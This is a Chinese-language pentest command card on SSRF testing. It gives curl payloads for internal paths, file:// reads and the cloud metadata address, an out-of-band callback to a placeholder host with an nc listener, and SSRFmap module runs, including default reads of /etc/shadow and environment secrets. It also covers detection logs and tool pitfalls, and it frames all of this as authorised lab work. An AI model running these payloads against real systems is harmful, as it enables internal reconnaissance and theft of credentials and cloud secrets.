# SSRF 探测与失败分支（R-WEB-36）

- 服务：HTTP/HTTPS Web 应用 ｜ 端口：`<PORT>`（本地监听/回连另用 `<LPORT>`） ｜ 动作：验证服务端 URL 获取能力、内网/本地文件访问与协议限制、SSRFmap 模块复核与带外回调监听确认 ｜ 工具：`curl`、`nc`（或 `ss`/`tcpdump` 留档；补写）、`ssrfmap`（上游固定提交脚本入口 `python ssrfmap.py`，非系统命令，补写） ｜ 适用系统与版本：curl 8.x（原 R-WEB-36 实测，本地靶场 Python/Flask URL 获取接口）；SSRFmap 0.1.0（上游 `swisskyrepo/SSRFmap` 固定提交 `290e07d75c52d68e021b6d0b4200c2a41ea20365`，要求 Python ≥3.12，非 Kali 默认包） ｜ 前提：获得书面授权；接口从请求参数/头/体读取 URL 由服务端请求；SSRFmap 高危模块多涉及 RCE/口令/写文件（本卡只收只读/带外确认类单元），无人值守务必显式写 `-m` 与 `--logfile` 且避开带 `input(` 交互提示的模块 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<CLOSED_PORT>`、`<CALLBACK_HOST>`、`<CALLBACK_PATH>`、`<REQ_FILE>`、`<PARAM>`、`<LPORT>`、`<LOG_FILE>` ｜ 证据状态：文档核对（R-KALI-048 补写；原 R-WEB-36 段落保留原靶场实测）

## 内网与本地文件访问验证

`curl -sS --get --data-urlencode 'url=http://<TARGET_IP>:<PORT>/internal' "http://<TARGET_IP>:<PORT>/fetch"`
条件：需要确认服务端能否访问同一主机上的内网/仅本地路径时使用。
作用：把服务端回环地址作为 URL 参数传入，观察响应是否返回内部路径内容；本地返回内部标记文本，说明接口存在服务端请求转发。
`curl -sS --get --data-urlencode 'url=file:///etc/hostname' "http://<TARGET_IP>:<PORT>/fetch"`
条件：后端使用允许 `file://` 的通用 URL 客户端且未做协议白名单时使用。
作用：验证服务端本地文件读取；本地返回主机名文本，说明需要限制协议和路径，而不只限制 HTTP 主机。
`curl -sS --get --data-urlencode 'url=gopher://<TARGET_IP>:<PORT>/_x' "http://<TARGET_IP>:<PORT>/fetch"`
条件：需要验证客户端对非 HTTP 协议的处理、是否存在协议白名单时使用。
作用：本地返回 `fetch_error=URLError: <urlopen error unknown url type: gopher>` 与 400，说明该客户端不支持 gopher；不同客户端/库的结果可能不同，不能据此断言所有协议都安全。

## 连接失败与带外回调

`curl -sS -w ' code=%{http_code}\n' --get --data-urlencode 'url=http://<TARGET_IP>:<CLOSED_PORT>/' "http://<TARGET_IP>:<PORT>/fetch"`
条件：需要区分“请求被过滤”与“连接被拒绝/超时”时使用。
作用：指向未监听端口，本地返回 `fetch_error=URLError: <urlopen error [Errno 111] Connection refused>` 与 400；错误类型和耗时是判断出站能力的依据。
`curl -sS --get --data-urlencode 'url=http://<CALLBACK_HOST>/<CALLBACK_PATH>' "http://<TARGET_IP>:<PORT>/fetch"`
条件：存在盲 SSRF 或需要确认服务端真实出站时使用；`<CALLBACK_HOST>` 必须是授权可控监听器。
作用：让服务端访问带外回连地址，监听端收到请求即证明服务端发起了连接；若没有回连，检查 DNS、出口策略、防火墙和代理设置。
`curl -sS --get --data-urlencode 'url=http://169.254.169.254/latest/meta-data/' "http://<TARGET_IP>:<PORT>/fetch"`
条件：仅在云环境授权测试且已允许访问元数据地址时使用；本地隔离靶场没有该地址。
作用：检查云元数据访问面；该地址可能被云厂商、网络策略或 WAF 拦截，需根据实际云环境与授权范围判断，不能直接外推到所有部署。

## 预期输出与失败分支

- 本地靶场对内网路径返回内部标记文本，对 `file:///etc/hostname` 返回主机名，对 gopher 返回 `unknown url type: gopher`，对关闭端口返回 `Connection refused` 与 400；这些分支分别对应“成功读取”“协议不支持”“连接失败”。
- 常见失败包括 URL 主机白名单/协议白名单、DNS 解析失败、禁止重定向、代理配置、IPv6 回环过滤、云元数据访问限制和请求超时；应记录原始状态码、错误文本和响应时间。
- 仅看到应用返回 400 或空响应不能证明没有 SSRF，可能只是回显被过滤或响应未渲染；带外回调和目标出站日志是更直接的证据。
- 本地测试只访问回环与系统文件，不向外部网络或云元数据地址探测；该分支在授权环境中才可使用。

## 对应检测观测

- 目标 Web 日志出现带 URL 参数的请求及内网地址、`file://`、`gopher://`、元数据地址等特征；应用侧日志可能出现 URL 解析异常和出站连接错误。
- 服务端所在网络的出口日志、DNS 查询日志、代理日志和防火墙日志可记录实际连接目标；带外监听器记录请求时间、源地址和路径。
- 内网服务日志可能出现来自 Web 服务器的异常访问；云环境中的元数据访问可能触发云审计或安全告警。

## SSRFmap 与带外监听对照补写（R-KALI-048）
`curl -sS --get --data-urlencode 'url=http://<CALLBACK_HOST>:<LPORT>/<CALLBACK_PATH>' "http://<TARGET_IP>:<PORT>/fetch"`
条件：在本地授权隔离靶场需要把原卡不带端口的回调 URL 改为显式指向授权监听端 `<CALLBACK_HOST>:<LPORT>`（例如自建回连测试监听端口）来核对服务端带外回连路径时使用；下面配套的监听端命令与本条成对运行，只用于自有/授权环境。
作用：向目标 `/fetch` 的 `url` 参数写入 `http://<CALLBACK_HOST>:<LPORT>/<CALLBACK_PATH>` 并把每次参数值 URL 编码（`--data-urlencode` 会编码 `:`, `/` 等字符为百分号形式再交给应用 URL 解码），由服务端请求该 URL。相比“把回连主机写进请求参数本身”的被动预期，真正的带外盲 SSRF 证据是**服务端侧发出了新出站连接**——这必须在独立监听端（下方 `nc` 或带时间戳抓包）确认来源 IP 是目标服务器出站地址，而不是测试者本机对 `<CALLBACK_HOST>` 的访问回显。若响应同步返回目标页内容（非盲 SSRF）可直接看响应；若返回空/固定页面（盲 SSRF）且监听器无任何入站记录，先排查内网 ACL/代理/DNS 与回连路由而非直接下“无 SSRF”结论。
`nc -lvn <LPORT>`
条件：在授权回连接收主机上临时监听 `<LPORT>` 的 TCP 端口，接收来自目标服务端的盲 SSRF HTTP 回连请求（配合上面 `curl` 回连 URL）时使用；若期望看到原始 HTTP 请求头请用可读出收到字节的可执行客户端连接，或直接用下方监听方式配合抓包核对，因为标准 GNU/OpenBSD `nc` 仅会把收到内容打印到标准输出（GET 型 SSRF 会发 HTTP 请求文本，部分 URL 客户端在非 HTTP 协议下也可能连上 TCP 后不发字节导致 `nc` 暂时无输出）。
作用：`nc -lvn <LPORT>` 中 `-l` 表示监听、`-v` 详细输出（打印对端连接来源 IP/端口，来自 stderr）、`-n` 禁止对来源做反向 DNS 解析加快显示；监听进程保持前台运行直到收到连接或手动 Ctrl+C 结束。注意 `nc` 收到连接后通常是**单向把本机 stdin 发给对方、屏幕打印对方发来的数据**，如果你启动后键盘敲过回车可能提前向对方写入/关闭——若只想被动记录请求头与来源、稳定回复 HTTP 200 让 SSRF 客户端结束，用 `nc -lvn <LPORT>` 观察首屏打印文本（形如请求行 `GET /<CALLBACK_PATH> HTTP/1.1` 与 `Host: <CALLBACK_HOST>`）或同环境 `tcpdump -nn -i any tcp port <LPORT>` 同步留存五元组与包时间戳。监听 1024 以下特权端口需 root，选 ≥1024 的 `<LPORT>` 普通用户即可。
`python ssrfmap.py -r <REQ_FILE> -p <PARAM> -m readfiles --logfile <LOG_FILE>`
条件：已从上游固定提交 `290e07d75c52d68e021b6d0b4200c2a41ea20365` 自行取得 SSRFmap 源码（非 Kali 包），在隔离虚拟环境准备好 Python ≥3.12 与 `pyproject.toml` 钉定依赖后，对本地授权靶场请求文件 `<REQ_FILE>` 中的参数 `<PARAM>` 做最基础的 `file://` 本地文件读取模块复核时使用；候选清单写 `ssrfmap ...` 入口名，但上游仓库**没有打包成系统 `ssrfmap` 命令**，入口脚本是仓库根目录 `ssrfmap.py`。
作用：候选 `ssrfmap` 配 `-r`/`-p`/`-m` 三个参数的写法 中 `-r`、`-p`、`-m` 三个长/短参名在 `ssrfmap.py` 的 argparse 里完全真实存在（`-r` `dest=reqfile` 且 `required=True` 必填，`-p` `dest=param` 也标了 `required=True` 必填，`-m` `dest=modules` 非必填但**强烈建议显式指定**）。本单元用低危只读模块 `readfiles` 作示例替换通用占位，并显式加 `--logfile <LOG_FILE>`——**默认日志文件固定写在 `ssrfmap.py` 所在脚本目录下的 `SSRFmap.log` 且以 mode="w" 每次覆盖**，源码目录只读或同目录有旧日志时要么报权限异常被 try/except 吞掉只留 stderr 文本、要么把上次日志抹掉，显式 `--logfile` 指向可控审计目录才能保留每次证据。启动时工具会把工作目录 `os.chdir` 切到脚本父目录（`core/ssrf.py` `change_current_dir`），从别处调绝对路径脚本时相对 `./modules`、`data/ports`、`loot/` 都以仓库根目录为准，`<REQ_FILE>` 和 `--logfile` 建议先传绝对路径（代码会先 `args.reqfile = os.path.abspath(args.reqfile)` 再 `chdir`，所以请求文件相对路径按启动时目录解析没问题）。
`python ssrfmap.py -r <REQ_FILE> -p <PARAM> -m portscan --level 1 --logfile <LOG_FILE>`
条件：授权隔离靶场需要对服务端回环 `127.0.0.1` 的已知常见端口开放面做 SSRF 内网端口探测对照，并把 `--level` 固定在 1 避免注入十进制/十六进制/变形绕过串时使用（本单元参数同样适用于无 SSRFmap 安装的对照记录，未安装时不要直接运行）。
作用：`portscan` 模块先做一次基线请求 `r = requester.do_request(args.param, "")`（payload 为空串），然后从 `data/ports` 读端口列表——实测上游文件是 **8282 行端口**（帮助/README 文字写 `Scan top 8000 ports` 只是概数，线程池用默认 `max_workers=None` 并发提交所有端口任务），按 `--level` 调用 `core/utils.py` 的 `gen_ip_list("127.0.0.1", args.level)`：level=1 只生成 `127.0.0.1` 本身；level 2 起增加 `0.0.0.0`、`localhost`、IPv6 简写与 `127.1` 等短写变体；level 3 再加公共 DNS 重定向域名（如 `.nip.io`、`localtest.me`）与随机 `127.*` 地址（**level 3 会触发外部 DNS 查询**，非隔离外网环境勿随意调高）；level 4/5 继续加十进制/八进制/十六进制/溢出点分/圈字变形。所以**对单个端口级复核或无人值守最小测试，`--level` 越小越可控**（帮助里 `--level` 带 `nargs="?" const=1 default=1 type=int`，只写 `--level` 不带数字等于 1，传整数 1–5）。该模块用响应文本比对判 open/filtered：仅当响应非空且不含 `Connection refused` 且与基线响应不同时标 `open`，与基线相同则标 `filtered`——非标准 SSRF 回显（只回布尔状态码或固定页面）会让它对 8282 端口大量打印 `filtered` 或漏报，结果必须人工抽样复核。
`python ssrfmap.py -r <REQ_FILE> -p <PARAM> -m httpcollaborator --lhost=<CALLBACK_HOST> --lport=<LPORT> --logfile <LOG_FILE>`
条件：需要让 SSRFmap 代替手工 curl 向 `<PARAM>`（或逗号分隔的多个参数名，本模块内部自行按 `,` 拆分参数名）注入指向授权回连地址 `<CALLBACK_HOST>:<LPORT>` 的 URL 以验证盲 SSRF 出站时使用；对应的接收监听端需另行准备（SSRFmap 本模块自身**不启动监听器**）。
作用：源码 `modules/httpcollaborator.py` 是本仓库最接近“Burp Collaborator 式带外回连验证”的模块：从 `--lhost`/`--lport` 取值（若漏给这两个参数会执行 `input("Server Host:")` / `input("Server Port:")` **卡在交互式输入提示上**——无人值守必须显式给全 `--lhost` 与 `--lport`！），构造 `http://<CALLBACK_HOST>:<LPORT>/?参数名` 形式的 HTTP payload 通过 `requester.do_request` 发送。关键陷阱在监听配合：虽然 SSRFmap 有一个 `-l` 监听器选项，但在 `core/ssrf.py` 里 `if args.handler and args.lport and args.handler == "1":` 只有 `-l` 不带参数（`nargs="?" const="1"`，所以值恰好为字符串 `"1"`）才启动内置默认反向 Shell Handler，而 `httpcollaborator` 按源码注释本意应搭配 `-l http`——这又会走 `load_handler("http")` 启动 `handlers/http.py` 的 HTTP 监听器。不过源码有两处对普通带外观测极不友好的硬编码：① 默认反向 Shell Handler（`core/handler.py`）绑定在 `("", port)` 即所有网卡，接收连接后在后台线程里 `print` 收到数据并在主线程 `while args.handler: handler.listen_command()` 里 `input("Shell> $ ")` **卡在键盘输入命令提示上**（输入 `exit` 分支里 `self.kill()` 之后还有个执行不到的 `send_command`，非交互脚本挂死）；② 若既没给 `-l` 又传了某个非预期 `-l` 组合（如给 `-l` 设了自定义名字但 `--lport` 漏给）则 `handler` 局部变量未初始化而末尾 `while args.handler` 直接抛 `NameError`。**因此做纯带外 SSRF 回连确认，最稳的方式是不用 `-l`，而是用第一条 `nc` 单元或独立日志监听在 `<LPORT>` 接回连**，SSRFmap 这边只跑模块注入。
`curl -sS --proxy "http://127.0.0.1:<PORT>" -H "X-SSRF-Test: local-lab" --get --data-urlencode "url=http://<CALLBACK_HOST>:<LPORT>/<CALLBACK_PATH>" "http://<TARGET_IP>:<PORT>/fetch"`
条件：在本地授权靶场核对“把请求本身也经本地抓包代理或显式请求头留痕”时的 curl 对照基线（当 SSRFmap 测不到预期回连时，先排除是目标过滤还是请求格式不对）；若不经代理复核可去掉 `--proxy` 项只保留自定义标记头 `-H`。
作用：`-H` 给测试请求加一个自定义标记头（例如授权靶场 WAF/日志中识别本次授权测试流量的标识），`--data-urlencode` 确保 URL 参数正确编码；`--proxy` 仅在 `<PORT>` 确有本地授权代理监听时加上用于在 Burp/抓包代理里看明文请求与目标返回状态码（不要在生产未授权环境滥用）。与 SSRFmap 自带的 `--proxy`（传给 requests 的 `proxies` 字典）对照时，SSRFmap 的 `--proxy` 是把工具发往目标 Web 接口的**入向请求**经代理，跟目标服务端随后发起的**出向 SSRF 回连**是否过代理解耦——不要用工具入向代理抓包无流量推断服务端没发出站。

## SSRFmap 源码边界、模块清单与失败分支（R-KALI-048）

- **非默认包、Python 与依赖版本核对（任务行“工具是否 Kali 默认/常见需核对”）**：SSRFmap 上游仓库为 <https://github.com/swisskyrepo/SSRFmap>，固定提交 `290e07d75c52d68e021b6d0b4200c2a41ea20365`（提交时间 2026-08-10，许可 MIT，`LICENSE` 全文为 MIT License），`pyproject.toml` 项目名 `ssrfmap` 版本 `0.1.0`、要求 **`requires-python = ">=3.12"`**，运行依赖精确钉版 `dnslib==0.9.24`、`dnspython==2.6.1`、`flask==3.0.3`、`requests==2.31.0`、`tldextract==5.1.2`（锁文件 `uv.lock` 随仓库提供，官方 README 安装步骤为 `git clone` 后 `uv sync --frozen` 再用 `uv run python ssrfmap.py --help` 运行，也可用仓库 Dockerfile 构建容器运行）。**Kali 默认包池无 SSRFmap**：<https://http.kali.org/kali/pool/main/s/ssrfmap/> 与包页均返回 404，不能 `apt install ssrfmap`，也没有 `/usr/bin/ssrfmap` 命令；直接调用方式是 `python ssrfmap.py`（或 `uv run python ssrfmap.py`）。源码 `SourceFileLoader(...).load_module()` 加载模块的写法在现代 Python 3.12 已标弃用但当前仍可调用，故按上游 README 使用 Python 3.12 环境最稳妥。
- **候选 `-m` 模块参数全集与“不传 `-m` 会把交互式高危模块全跑一遍”大坑**：`ssrfmap.py` 中 `-m` **不是必填项**（`required=False`）。源码 `core/ssrf.py` 中：若 `args.modules is None`（用户漏写 `-m`）会打警告 `No modules (-m) defined, everything will be tested!` 然后**遍历 `self.modules` 集合里的所有加载模块依次实例化 `module.exploit(...)`**！而 `load_modules` 扫描 `./modules` 目录下文件名含 `.py` 的文件（包括作者留的模板文件 `template.py`——它的 `name` 是占位字符串，模块体里有多个 `input(...)` 提示）。再加上源码中 `redis.py`、`mysql.py`、`postgres.py`、`smtp.py`、`zabbix.py`、`custom.py`、`memcache.py`、`smbhash.py` 等模块**内部都调用了 `input(...)` 交互询问命令/账号/邮件内容**，所以**省略 `-m` 几乎必然在第一个需要 `input()` 的模块上挂住等键盘输入，并且在授权测试上触发了大量 RCE 利用载荷**。同理，`-m` 传了**拼错或不存在的模块名**时，源码内层 `for module in self.modules: if module.name == modname: ... break` 匹配不到就**静默跳过不报错**（不打“未知模块”警告、退出码仍可能是 0，终端没有任何模块输出让人误以为目标免疫 SSRF）。因此自动化前必须用下面清单核对准确的模块名字符串，并在小样本授权环境核对输出里出现 `Module '...' launched !` 才算真正执行了该模块。
- **23 个实际可用 `-m` 模块名清单（逐个按源码 `modules/*.py` 顶层 `name =` 变量核对）**：`alibaba`、`aws`、`axfr`、`consul`、`custom`、`digitalocean`、`docker`、`fastcgi`、`gce`、`github`、`httpcollaborator`、`memcache`、`mysql`、`networkscan`、`portscan`、`postgres`、`readfiles`、`redis`、`smbhash`、`smtp`、`socksproxy`、`tomcat`、`zabbix`（共 23 个非模板模块；`template.py` 是开发模板不算实战模块，但会被 `load_modules` 一并加载进内存集合——无 `-m` 跑全模块时它也会被执行并卡在 `input`）。`-m` 多模块用英文逗号分隔（`args.modules.split(",")`），模块匹配按 `module.name` 精确区分（拼写必须与上表完全一致，大小写敏感）。注意按本卡与任务“命令卡不写攻击性过度内容”的安全边界：本卡只收 `readfiles`（`file://` 文件读取）、`portscan`（回环端口读取探测）、`httpcollaborator`（HTTP 带外回连）三个相对低危验证模块的命令；`fastcgi`/`redis`/`github`/`zabbix`/`mysql`/`postgres`/`smtp`/`memcache`/`smbhash`/`tomcat` 等含远程命令执行、强制 SMB 认证或写存储区的模块以及 `socksproxy`（在本机起固定 9000 端口代理监听循环）仅在自有隔离实验台有完整快照/恢复措施时另行评估。
- **`readfiles` 落盘与数据外带风险**：`modules/readfiles.py` 不指定 `--rfiles` 时默认尝试读 `/etc/passwd`、`/etc/shadow`、`/etc/hosts`、`/proc/self/environ`、`/proc/self/cmdline`、若干 Web 应用源码路径与 `/proc/self/exe`（ELF 魔数检出时仅提示不打印到终端但写文件），用 `diff_text(r.text, default)` 算相对基线响应的新增行判断文件内容；指定 `--rfiles`（可带逗号分隔多个路径，省略值时 const=True）可读指定路径。它会把 `diff` 文本写到当前工作目录下的 `loot/` 下按目标 Host 安全化命名的子目录与安全化文件名 文件中（`core/utils.py` 的 `loot_path` 把非字母数字及 `.-_` 替换为下划线并去首尾点）。**这些落盘文件就是目标服务器上的敏感文件内容**（如 `/etc/shadow` 哈希、`/proc/self/environ` 里的环境变量密钥），放在仓库目录下绝不能提交到公开仓库（README 专门提醒 `loot/` 不提交）或未经审查外发；自动化只查差异不写敏感内容到共享终端日志时请提前清空或限制输出目录权限。还有容错坑：`readfiles.py` 在基线 `r` 不为 None 后对每次 `do_request` 的结果直接 `r.text` 不判 `None`——`requester.do_request` 捕获 requests 异常时返回 `None`（`core/requester.py` 末尾 `except Exception as error: logging.error(error); return None`），中途目标超时/断开时会抛未捕获 `AttributeError` 使程序异常退出（非零退出码）。
- **请求文件解析与参数替换方式（`core/requester.py` 精确规则）**：`-r` 请求文件按原始 HTTP 报文解析（首行必须严格匹配 `METHOD PATH HTTP/1.x` 正则，请求头按第一个冒号切名值并去首尾空格，支持以 `\r\n\r\n` 或 `\n\n` 分割 body——Burp 导出的原始请求直接可用，但注意如果直接从工具复制成 LF 换行仍能识别 body，若混用换行建议原样保存 Burp 原始报文）。请求发送的目标主机端口取文件里的 `Host:` 头拼接 `protocol://` + `self.host` + `self.action`：`--ssl`（`nargs="?" const=True`）会把协议从 `http` 改成 `https` 且**永不校验 TLS 证书**（`requests` 固定传 `verify=False` 并全局屏蔽 `InsecureRequestWarning`），同时注意 URL 里的 scheme 是改 `self.protocol` 字段而 Host 头里是否带端口影响最终连接目标端口（Host 带 `:8443` 则连 8443，Host 只有域名时 HTTPS 默认连 443）。注入位置规则：
  - 默认**整体替换**选中参数的值；若在参数原值里放标记 `*FUZZ*`（源码常量 `FUZZ_MARKER = "*FUZZ*"`，精确大小写）则只把标记替换为 payload、保留参数值前后的固定文本（GET/Header/表单/JSON/multipart 均支持该前缀后缀保留逻辑）。
  - 支持 GET 参数（在 `self.action` 查询串正则匹配 `[?&]` 后接参数名再跟 `=`）、请求头（`-p` 填请求头名，大小写不敏感匹配已有头名替换值）、POST 和 PUT 请求体（其他非 GET/POST/PUT 方法如 DELETE/PATCH 会在 `do_request` 抛 `Unsupported HTTP method` 并记录 error 返回 None！）、`application/json`（按 JSON 解析成 dict 替换对应键值后重新 `json.dumps`）及 `multipart/form-data`（按 boundary 解析对应字段名替换）。请求头里的 `Content-Length` 在 POST/PUT 发送前会自动删掉交给 requests 重算，不用担心原请求体长度失效；但 **XML body 注入必须在目标字段放 `*FUZZ*`**（源码对 `application/xml` 没有按 XML 标签名寻参逻辑，只检查 XML 字符串里存在参数子串和 `*FUZZ*`，否则报 `No XML injection point found! Use *FUZZ* in the target field.`）。若 `-p` 指定的参数名在 body/header 中不存在，`do_request` 抛 `ValueError` 被捕获记 error 日志并返回 `None`（不会帮你新增一个不存在的参数，`-p` 名字必须来自原始请求里已有的字段）。请求发出超时默认 `timeout=3` 秒（`do_request` 形参默认 3 秒）。
- **退出码与网络错误判读**：`-r` 文件打不开时 `Requester` 抛 `SystemExit`（触发 `raise SystemExit from None`——**注意 `SystemExit` 不带参数时 `code` 为 `None`，Python 进程最终退出码是 0**（这是 Python 极易误判的细节）——`except OSError: logging.error("File not found"); raise SystemExit from None` 打印错误日志后**进程退出码是 0**，自动化脚本若不查 stderr/stdout 是否含 `File not found` 会把“请求文件没读到”当成正常跑完！argparse 缺必填 `-r` 或 `-p` 则由 argparse 自己 `sys.exit(2)` 返回退出码 **2**；加载指定 `-l` handler 名字在 `handlers/` 下找不到文件时 `exit(1)` 返回 **1**；`while args.handler` 未绑定局部变量抛 `NameError` 或未捕获 `AttributeError` 等 Python 异常也返回 **1**）。所有模块正常跑完也返回 0（包括拼错 `-m` 一个模块都没执行的情况），验证脚本必须结合日志里的 `Module '...' launched !`、回连监听器记录与 `loot/` 差异结果三重确认。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 实测内网路径、`file://`、gopher、关闭端口与错误响应；云元数据与带外回调命令按授权测试流程整理，本地未访问外部地址；相关机制见 [SSRF与出口控制](../../SSRF与出口控制/README.md)。
- R-KALI-048 补写来源（取得 2026-12-30，静态核对未执行脚本/未发 SSRF 载荷）：上游仓库 `swisskyrepo/SSRFmap` 固定提交 `290e07d75c52d68e021b6d0b4200c2a41ea20365`（2026-08-10，<https://github.com/swisskyrepo/SSRFmap/tree/290e07d75c52d68e021b6d0b4200c2a41ea20365>，MIT 许可见 `LICENSE`）：核对 `ssrfmap.py`（argparse 全量选项与默认值、日志文件默认路径与 `"w"` 覆盖、`urllib3` 屏蔽 SSL 告警）、`core/ssrf.py`（`change_current_dir` 切目录、`load_modules` 遍历 `./modules` 含 `.py` 文件名、`SourceFileLoader` 加载、`module.name == modname` 匹配与无 `-m` 跑全部模块、`args.handler` 启动与 `while args.handler` 循环逻辑）、`core/requester.py`（HTTP 报文行/头/body 解析、仅支持 GET/POST/PUT、`*FUZZ*` 标记保留前后缀、JSON/XML/multipart 替换规则、Content-Length 去除重算、timeout=3 秒、`verify=False`、异常返回 None）、`core/utils.py`（`gen_ip_list` 1–5 级变形、DNS 重定向域名、`loot_path` 路径安全化与 `loot/` 落盘）、`modules/portscan.py`（`data/ports` 8282 行与线程池并发、`open`/`filtered` 判定逻辑）、`modules/readfiles.py`（默认文件列表、`--rfiles` 参数与 `loot/` 写入）、`modules/httpcollaborator.py`（`--lhost`/`--lport` 缺省 `input` 提示、payload 生成、不自行监听）、`modules/custom.py` 等含 `input(` 模块列表、`modules/template.py`（模板占位名）、`core/handler.py` 与 `handlers/http.py`、全部 23 个 `modules/*.py` 的顶层 `name` 变量、各 `examples/request*.txt` 示例、`pyproject.toml`（Python ≥3.12 与精确钉版依赖、`uv` 打包方式）、`Dockerfile`（Python 3.12.4 alpine 与 `ENTRYPOINT` 调用形式）与 `README.md`。Kali 源包池 <https://http.kali.org/kali/pool/main/s/ssrfmap/> 返回 HTTP 404。补写文字 MIT。
